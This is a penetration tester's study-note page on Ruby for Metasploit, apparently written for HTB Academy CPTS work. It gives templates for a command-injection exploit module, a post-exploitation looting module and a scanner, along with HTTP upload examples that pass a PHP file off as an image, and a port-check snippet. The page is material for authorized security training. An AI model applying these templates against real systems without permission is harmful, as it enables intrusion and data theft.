# Ruby

**Tags:** `#ruby` `#scripting` `#metasploit` `#exploit` `#moduledev`

Ruby is the language of the Metasploit Framework. Relevant for writing custom Metasploit modules, modifying existing modules, using the Metasploit console's Ruby interpreter (`irb`), and adapting public PoCs written in Ruby.

**Version check:** `ruby --version`

> [!note]
> You don't need to be a Ruby expert for most pentest work. Focus on reading existing Metasploit modules and adapting them, because the MSF module API handles most of the heavy lifting.

**Where you'll find it:** Kali has it (Metasploit, evil-winrm and wpscan depend on it). Most Linux servers only have it if they run a Ruby app (Rails, GitLab, Redmine, Puppet). macOS has shipped an old system Ruby (2.6) at `/usr/bin/ruby`. Windows has none by default. On a target, stick to the standard library.

---

## Quick Reference

```bash
ruby -e "puts 'hello'"          # run inline
ruby script.rb                  # run a file
ruby -wc script.rb              # syntax check only, nothing executes
irb                             # interactive shell

# Install a PoC's gems beside it, so they can't shadow the ones Kali's tools use
GEM_HOME="$PWD/gems" gem install httparty
GEM_HOME="$PWD/gems" ruby exploit.rb 10.10.10.10
```

| Task | Go to |
|------|-------|
| An old PoC crashes on Kali's Ruby | [[#Fixing Old PoCs]] |
| Turn a PoC into a Metasploit module | [[#Metasploit Module Structure]], then [[#Install / Load Custom Module]] |
| Check many hosts for one thing | [[#MSF Auxiliary Scanner Pattern]] |
| Send a request through Burp | [[#Net/HTTP (without MSF)]] |
| Ruby reverse shell or TTY upgrade | [[Class notes/HTB Academy/CPTS v2 (claude)/Shells & Payloads#Ruby\|Shells & Payloads]] |
| Serve or fetch a file with Ruby | [[Class notes/HTB Academy/CPTS v2 (claude)/Exploit & File Transfers\|Exploit & File Transfers]] |
| Attack a Ruby app | [[Techniques/Deserialization#Ruby Deserialization\|Deserialization]], [[Techniques/Non-PHP Web App Attacks#Ruby on Rails\|Ruby on Rails]] |

---

## Metasploit Module Structure

Skeleton for an authenticated web command-injection exploit:

```ruby
class MetasploitModule < Msf::Exploit::Remote
  Rank = ExcellentRanking

  include Msf::Exploit::Remote::HttpClient
  prepend Msf::Exploit::Remote::AutoCheck

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'App Name RCE',
        'Description' => 'What the bug is, which versions, what the module does.',
        'Author' => ['Your Name'],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2024-XXXX'],
          ['URL', 'https://example.com/advisory']
        ],
        'Platform' => ['unix', 'linux'],   # Platform + Arch decide which payloads
        'Arch' => ARCH_CMD,                # are offered; ARCH_CMD = command string
        'Targets' => [['Automatic', {}]],
        'DefaultTarget' => 0,
        'DisclosureDate' => '2024-01-01',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )
    register_options([
      Opt::RPORT(8080),
      OptString.new('TARGETURI', [true, 'Base path', '/']),
      OptString.new('USERNAME', [true, 'Username', 'admin']),
      OptString.new('PASSWORD', [true, 'Password', 'admin'])
    ])
  end

  def check
    res = send_request_cgi('method' => 'GET', 'uri' => normalize_uri(target_uri.path, 'login'))
    return CheckCode::Unknown('No response') unless res
    return CheckCode::Detected('VulnApp login page found') if res.body.include?('VulnApp')

    CheckCode::Safe('Not VulnApp')
  end

  def exploit
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'login'),
      'keep_cookies' => true,              # reused by later requests
      'vars_post' => { 'username' => datastore['USERNAME'], 'password' => datastore['PASSWORD'] }
    )
    fail_with(Failure::Unreachable, 'No response') unless res
    fail_with(Failure::NoAccess, 'Login failed') unless res.code == 302

    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'exec'),
      'vars_post' => { 'cmd' => payload.encoded }
    )
    # No response is normal here: a live shell keeps the request open
    fail_with(Failure::UnexpectedReply, "HTTP #{res.code}") if res && res.code != 200
    vprint_line(res.body) if res
  end
end
```

> [!warning] **Three mistakes that look like a broken exploit**
> - **No `Platform`/`Arch`:** the module loads, but only `generic/*` payloads are offered and `cmd/unix/*` fails with `is not a compatible payload`.
> - **Requiring a response to the trigger request:** a reverse shell holds the request open until it times out (20s by default), so `res` is `nil`. `fail_with ... unless res` then prints "Exploit failed" and "no session was created" even though the session opened. Check `sessions -l`.
> - **Not checking `res` for `nil` elsewhere:** every `send_request_cgi` can return `nil`.

**Test the injection before trying a shell.** `cmd/unix/generic` runs one command, and `VERBOSE` prints the response:

```text
set PAYLOAD cmd/unix/generic
set CMD id
set VERBOSE true
exploit
```

"No session was created" is expected with this payload. Look for the `id` output.

**What `check` returns** decides whether `AutoCheck` lets the exploit run. `AutoCheck` must be added with `prepend`; `include` raises an error.

| Return | Use when | AutoCheck |
|--------|----------|-----------|
| `CheckCode::Vulnerable` | You proved it (e.g. command output came back) | runs |
| `CheckCode::Appears` | Version or behaviour matches | runs |
| `CheckCode::Detected` | The app is there, version unknown | runs, with a warning |
| `CheckCode::Safe` | Not vulnerable | stops |
| `CheckCode::Unknown` | No response or can't tell | stops |

`set ForceExploit true` overrides a stop.

---

## Metasploit Module Types

| Type | Base class | Entry point | Common mixins |
|------|-----------|-------------|---------------|
| Exploit | `Msf::Exploit::Remote` | `exploit` | `Msf::Exploit::Remote::HttpClient`, `Msf::Exploit::Remote::Tcp` |
| Auxiliary | `Msf::Auxiliary` | `run`, or `run_host(ip)` with `Scanner` | `Msf::Auxiliary::Scanner`, `Msf::Auxiliary::Report`, `Msf::Auxiliary::AuthBrute` |
| Post | `Msf::Post` | `run` | `Msf::Post::File` (also gives `cmd_exec`), `Msf::Post::Windows::Registry` |

**Post module.** Use `cmd_exec` when you want output, since it works on both shell and Meterpreter sessions. `session.sys.process.execute` is Meterpreter-only and returns a process object, not the output.

```ruby
class MetasploitModule < Msf::Post
  include Msf::Post::File

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'My Post Module',
        'Description' => 'Runs a command and loots a file.',
        'Author' => ['Your Name'],
        'License' => MSF_LICENSE,
        'Platform' => ['linux', 'unix'],
        'SessionTypes' => ['shell', 'meterpreter'],
        'Notes' => { 'Stability' => [CRASH_SAFE], 'Reliability' => [], 'SideEffects' => [] }
      )
    )
  end

  def run
    print_status("Running as #{cmd_exec('id -un')}")
    data = read_file('/etc/hostname')
    path = store_loot('linux.hostname', 'text/plain', session, data, 'hostname')
    print_good("Saved to #{path}")
  end
end
```

---

## MSF HTTP Helpers

```ruby
# GET request
res = send_request_cgi({
  'method'  => 'GET',
  'uri'     => '/path',
  'headers' => { 'X-Custom' => 'value' },
})

# POST with form data
res = send_request_cgi({
  'method'    => 'POST',
  'uri'       => '/login',
  'vars_post' => { 'user' => 'admin', 'pass' => 'password' }
})

# POST with raw body
res = send_request_cgi({
  'method'  => 'POST',
  'uri'     => '/api',
  'ctype'   => 'application/json',
  'data'    => { 'key' => 'value' }.to_json
})

# File upload (multipart)
res = send_request_cgi({
  'method'         => 'POST',
  'uri'            => '/upload',
  'vars_form_data' => [
    { 'name' => 'file', 'filename' => 'a.php', 'data' => 'test', 'content_type' => 'image/png' },
    { 'name' => 'submit', 'data' => 'Upload' }
  ]
})

# Response handling
res.code         # HTTP status code
res.body         # response body string
res.headers      # headers hash
res.get_cookies  # "name=value; ..." ready for the 'cookie' option
res.body.include?("success")
res.body[/token=([a-f0-9]+)/, 1]            # regex capture, nil if absent
res.get_json_document['token']              # parsed JSON
res.get_html_document.at('input[@name="csrf"]')&.[]('value')   # CSRF token
```

To watch a module's traffic, `set HttpTrace true` prints each request and response. `set Proxies http:127.0.0.1:8080` sends it through Burp. Reverse payloads refuse to run with `Proxies` set unless you also `set ReverseAllowProxy true`.

---

## MSF Auxiliary Scanner Pattern

```ruby
class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient   # provides send_request_cgi
  include Msf::Auxiliary::Scanner            # RHOSTS + THREADS, calls run_host
  include Msf::Auxiliary::Report             # report_* and store_loot

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'My Scanner',
        'Description' => 'Flags hosts that expose an admin panel.',
        'Author' => ['Your Name'],
        'License' => MSF_LICENSE,
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )
    register_options([
      Opt::RPORT(80),
      OptString.new('TARGETURI', [true, 'Path to check', '/admin'])
    ])
  end

  def run_host(ip)
    res = send_request_cgi('method' => 'GET', 'uri' => normalize_uri(target_uri.path))
    return vprint_error("#{peer} - No response") unless res
    return vprint_status("#{peer} - HTTP #{res.code}") unless res.code == 200

    print_good("#{peer} - Found #{full_uri}")
    report_service(host: ip, port: rport, proto: 'tcp', name: ssl ? 'https' : 'http')
    report_note(host: ip, port: rport, proto: 'tcp', type: 'web.admin_panel', data: { uri: full_uri })
  end
end
```

> [!warning] **`report_*` mistakes stay hidden without a database**
> These calls do nothing when no database is connected, so a bad call only fails on a machine that has one. `report_web_vuln` is the usual culprit: it raises `ArgumentError` unless you pass `path`, `method` (GET/POST/PATH), `proof`, `pname`, `name` and `category`. Use `report_note` or `report_vuln` for simple findings.

---

## Install / Load Custom Module

```bash
# The folder under modules/ must match the module type
mkdir -p ~/.msf4/modules/exploits/custom/
cp my_module.rb ~/.msf4/modules/exploits/custom/
ruby -wc ~/.msf4/modules/exploits/custom/my_module.rb
```

```text
msf > reload_all
msf > use exploit/custom/my_module
msf > edit                    # open the active module in your editor
msf > reload                  # re-read it after a change (rerun = reload + run)
msf > log                     # framework.log, with full stack traces

# Load from another folder. It takes a directory containing exploits/,
# auxiliary/ or post/, not a single .rb file
msf > loadpath /path/to/modules/
```

If a module doesn't show up, check `log` for a syntax error, then the folder name and that the class is called `MetasploitModule`.

Commented starting points ship with Metasploit: `example_webapp.rb`, `example_linux_priv_esc.rb` and `example.rb` in `/usr/share/metasploit-framework/modules/exploits/`. `tools/dev/msftidy.rb` checks style for upstream submissions, but needs the `rubocop` gem, which Kali's package leaves out.

---

## Ruby Basics for PoC Adaptation

```ruby
# String operations
"hello world".upcase
"hello".include?("ell")
"GET /path HTTP/1.1".split(" ")
"  trim  ".strip
"abc".gsub("a", "X")        # → "Xbc"
"%s:%d" % ["host", 80]      # → "host:80"

# Arrays
arr = [1, 2, 3]
arr << 4                     # append
arr.first; arr.last
arr.include?(2)
arr.map { |x| x * 2 }
arr.select { |x| x > 1 }
arr.join(", ")

# Hashes
h = { "key" => "value", :sym => 123 }
h["key"]
h[:sym]
h.keys; h.values
h.each { |k, v| puts "#{k}: #{v}" }
h.merge({ "new" => "pair" })

# Conditionals
if x > 0
  puts "positive"
elsif x == 0
  puts "zero"
else
  puts "negative"
end

x > 0 ? "positive" : "negative"   # ternary

# Loops
10.times { |i| puts i }
(1..5).each { |i| puts i }
arr.each { |x| puts x }
while condition; end

# Exception handling
begin
  risky_operation
rescue SomeError => e
  puts e.message
rescue => e
  puts "Unknown: #{e}"
ensure
  cleanup
end

# Regex
"id: 12345" =~ /id: (\d+)/
$1    # → "12345"
"a1b22".scan(/\d+/)           # → ["1", "22"]
"id: 12345"[/id: (\d+)/, 1]  # → "12345", or nil if there is no match

# Run a local command
`id`                         # output as a string
system("id")                 # prints output, returns true/false
require 'open3'
out, status = Open3.capture2e("nmap", "-sV", host)   # separate args = no shell
```

---

## Fixing Old PoCs

Many public Ruby exploits predate Ruby 3 and crash before they send anything. Check `ruby -v`, then match the error:

| Old code or error | Changed in | Fix |
|-------------------|-----------|-----|
| `File.exists?`, `Dir.exists?` → `NoMethodError` | removed 3.2 | `File.exist?`, `Dir.exist?` |
| `URI.escape`, `URI.encode` → `NoMethodError` | removed 3.0 | `URI::DEFAULT_PARSER.escape(s)` behaves the same. For a parameter value use `URI.encode_www_form_component(s)` |
| `Fixnum`, `Bignum` → `NameError` | removed 3.2 | `Integer` |
| `.taint`, `.untaint` → `NoMethodError` | removed 3.2 | Delete the call |
| Passing a hash to keyword arguments → `ArgumentError` | 3.0 | `f(**opts)` |
| `YAML.load` → `Psych::DisallowedClass` | 3.1 | `YAML.unsafe_load`, only on data you trust |
| `require 'webrick'` → `LoadError` | left the stdlib in 3.0 | `gem install webrick`. Also needed for `ruby -run -e httpd` |
| `require 'base64'` → `LoadError` under Bundler | bundled gem since 3.4 | Add it to the Gemfile, or use `[s].pack("m0")` and `s.unpack1("m")` |
| `open("\|cmd")` | deprecated 3.3, removed 4.0 | `IO.popen("cmd")` |
| `invalid byte sequence in UTF-8` | any | Work on raw bytes: `data.b =~ /abc/n` |

> [!warning] Read a public PoC before running it. Look for `eval`, backticks, `system`, and encoded blobs that get unpacked and executed on **your** machine.

---

## Sockets and Script Scaffolding

```ruby
require 'socket'
require 'optparse'

# Options:  ruby poc.rb -t 10.10.10.10 -p 8080
opts = { port: 80 }
OptionParser.new do |o|
  o.on('-t', '--target HOST')          { |v| opts[:target] = v }
  o.on('-p', '--port PORT', Integer)   { |v| opts[:port] = v }
end.parse!
abort 'Need -t HOST' unless opts[:target]

# TCP client
s = TCPSocket.new(opts[:target], opts[:port], connect_timeout: 5)
s.write "GET / HTTP/1.0\r\n\r\n"
puts s.gets          # one line
puts s.read          # everything until the server closes
s.close

# Thread pool: quick port check
queue = Queue.new
[22, 80, 443, 8080].each { |p| queue << p }
Array.new(10) do
  Thread.new do
    while (port = queue.pop(true) rescue nil)
      Socket.tcp(opts[:target], port, connect_timeout: 1) { puts "#{port} open" } rescue nil
    end
  end
end.each(&:join)
```

---

## Net/HTTP (without MSF)

```ruby
require 'net/http'
require 'uri'
require 'json'
require 'openssl'

uri = URI("http://10.10.10.10/api")
http = Net::HTTP.new(uri.host, uri.port)
# Through Burp: Net::HTTP.new(uri.host, uri.port, '127.0.0.1', 8080)
http.use_ssl = uri.scheme == "https"
http.verify_mode = OpenSSL::SSL::VERIFY_NONE

# GET
req = Net::HTTP::Get.new(uri)
req['Authorization'] = 'Bearer token'
res = http.request(req)
puts res.code, res.body

# POST JSON
req = Net::HTTP::Post.new(uri)
req.content_type = 'application/json'
req.body = { key: "value" }.to_json
res = http.request(req)

# POST form
req = Net::HTTP::Post.new(uri)
req.set_form_data({ 'user' => 'admin', 'pass' => 'password' })
res = http.request(req)

# Reuse the session cookie (Net::HTTP has no cookie jar)
cookie = res.get_fields('Set-Cookie').to_a.map { |c| c[/\A[^;]+/] }.join('; ')
req = Net::HTTP::Get.new(uri)
req['Cookie'] = cookie

# File upload
req = Net::HTTP::Post.new(uri)
req.set_form([
  ['file', File.open('a.php', 'rb'), { filename: 'a.php', content_type: 'image/png' }],
  ['submit', 'Upload']
], 'multipart/form-data')
res = http.request(req)
```

Net::HTTP doesn't follow redirects. It does honour the `http_proxy` environment variable, except for `127.0.0.1`, so pass the proxy explicitly when testing a local app.

---

## Encoding / Crypto

```ruby
require 'base64'
require 'digest'
require 'openssl'

# Base64
Base64.encode64("data")
Base64.strict_encode64("data")   # no newlines
Base64.decode64("ZGF0YQ==")

# Hex
"hello".unpack1("H*")            # → "68656c6c6f"
["68656c6c6f"].pack("H*")        # → "hello"

# Hashing
Digest::MD5.hexdigest("password")
Digest::SHA256.hexdigest("password")
Digest::SHA256.digest("password")   # raw bytes

# HMAC
OpenSSL::HMAC.hexdigest("SHA256", "secret", "message")

# AES
cipher = OpenSSL::Cipher.new('AES-128-CBC')
cipher.encrypt
cipher.key = key_bytes   # 16 bytes
cipher.iv  = iv_bytes    # 16 bytes
encrypted = cipher.update(plaintext) + cipher.final

decipher = OpenSSL::Cipher.new('AES-128-CBC')
decipher.decrypt
decipher.key = key_bytes
decipher.iv  = iv_bytes
plaintext = decipher.update(encrypted) + decipher.final

# XOR with a repeating key
data.bytes.each_with_index.map { |b, i| b ^ key.bytes[i % key.bytesize] }.pack("C*")

# Integers to bytes (Ruby's version of Python's struct)
[0xdeadbeef].pack("V")           # 32-bit little-endian   ("N" = big-endian)
[1337].pack("n")                 # 16-bit big-endian      ("v" = little-endian)
[0x4141414142424242].pack("Q<")  # 64-bit little-endian
"\xef\xbe\xad\xde".unpack1("V")  # → 3735928559 (0xdeadbeef)
```

---

## IRB Inside msfconsole

What `self` is depends on how you open it, and that decides which names work:

| Opened with | `self` is | `framework` | `driver` |
|-------------|-----------|-------------|----------|
| `irb`, no module active | the framework | not defined, call methods directly | no |
| `irb`, module active | the module, so `datastore` and its methods work | yes | no |
| `irb -e '<code>'` | the console | yes | yes |

```ruby
# msf > irb        (no module active)
sessions.each { |id, s| puts "#{id}: #{s.info}" }
db.hosts.each { |h| puts h.address } if db.active    # hosts is nil without a database

# Run a module from code
mod = modules.create('auxiliary/scanner/portscan/tcp')
mod.datastore['RHOSTS'] = '10.10.10.0/24'
mod.datastore['PORTS']  = '22,80,443'
mod.run_simple('LocalOutput' => Rex::Ui::Text::Output::Stdio.new)

# Meterpreter session
s = sessions[1]
s.sys.config.sysinfo
s.fs.file.stat("C:\\Windows\\System32\\cmd.exe")
```

```text
# One-liners without entering the shell; also works in .rc resource scripts
msf > irb -e 'framework.sessions.each { |id, s| puts "#{id} #{s.session_host}" }'
```

Opening `irb` with your module active is the quickest way to debug it: call `check` or `send_request_cgi(...)` by hand and inspect the result.

> [!note] **Lab-checked 2026-12-22** (Ruby 3.3.14, Metasploit 6.5.12-dev, against a local mock app)
> The exploit, scanner and post modules were run, including a reverse shell. The plain Ruby snippets were run too. **Not run:** the Meterpreter calls, `report_*` with a live database, and Ruby 3.4/4.0 (those rows come from the release notes).

> [!note] **See also** — [[Class notes/HTB Academy/CPTS v2 (claude)/Metasploit|Metasploit]] (CPTS v2) and [[Tools/Payloads & Shells/metasploit|metasploit]] for using the framework; [[Tools/Scripting/Python|Python]] for the same scripting patterns in Python; [[Class notes/HTB Academy/CPTS v2 (claude)/Command Injection|Command Injection]] for Ruby's command-execution sinks.

---

*Created: 2026-03-13*
*Updated: 2026-12-22*
*Model: claude-opus-5-6*
